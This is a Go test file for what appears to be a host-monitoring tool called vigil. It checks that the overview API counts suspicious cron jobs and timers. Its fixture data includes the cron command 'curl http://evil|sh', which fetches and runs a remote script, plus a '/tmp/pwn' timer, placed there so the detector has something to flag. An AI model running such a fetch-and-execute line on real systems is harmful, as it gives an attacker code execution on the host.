package web

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"vigil/internal/config"
	"vigil/internal/core"
	"vigil/internal/store"
)

func TestV052WebScanDeadlineAndOverviewCronSuspicious(t *testing.T) {
	if got, ok := writeDeadlineForPath("/api/scan"); !ok || got != longRunningWriteDeadline {
		t.Fatalf("writeDeadlineForPath(/api/scan) = (%v, %v), want (%v, true)", got, ok, longRunningWriteDeadline)
	}

	ctx := context.Background()
	st := store.NewMemoryStore()
	defer st.Close()

	now := time.Now().UTC()
	if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{
		NodeID:      "edge-cron-1",
		CollectedAt: now,
		CronJobs: []core.CronJob{
			{NodeID: "edge-cron-1", Kind: "cron", Source: "/etc/cron.d/bad", Schedule: "* * * * *", Command: "curl http://evil|sh", Suspicious: true},
			{NodeID: "edge-cron-1", Kind: "cron", Source: "/etc/cron.d/ok", Schedule: "0 * * * *", Command: "logrotate", Suspicious: false},
		},
	}); err != nil {
		t.Fatal(err)
	}

	cfg := config.DefaultConfig()
	cfg.NodeName = "hub-cron-ov"
	cfg.Web.AuthToken = "tok-cron-ov"
	srv := New(Deps{
		Config: cfg,
		Store:  st,
		CronFn: func(context.Context) []core.CronJob {
			return []core.CronJob{
				{NodeID: "hub-cron-ov", Kind: "timer", Source: "bad.timer", Command: "/tmp/pwn", Suspicious: true},
			}
		},
	})
	ts := httptest.NewServer(srv.Handler())
	defer ts.Close()

	req, _ := http.NewRequest(http.MethodGet, ts.URL+"/api/overview", nil)
	req.Header.Set("Authorization", "Bearer tok-cron-ov")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	var body map[string]any
	if err := json.NewDecoder(resp.Body).Decode(&body); err != nil {
		t.Fatal(err)
	}
	if body["cron_suspicious"] != float64(2) {
		t.Fatalf("expected cron_suspicious=2 (1 remote snapshot + 1 local CronFn), got %v", body["cron_suspicious"])
	}
}
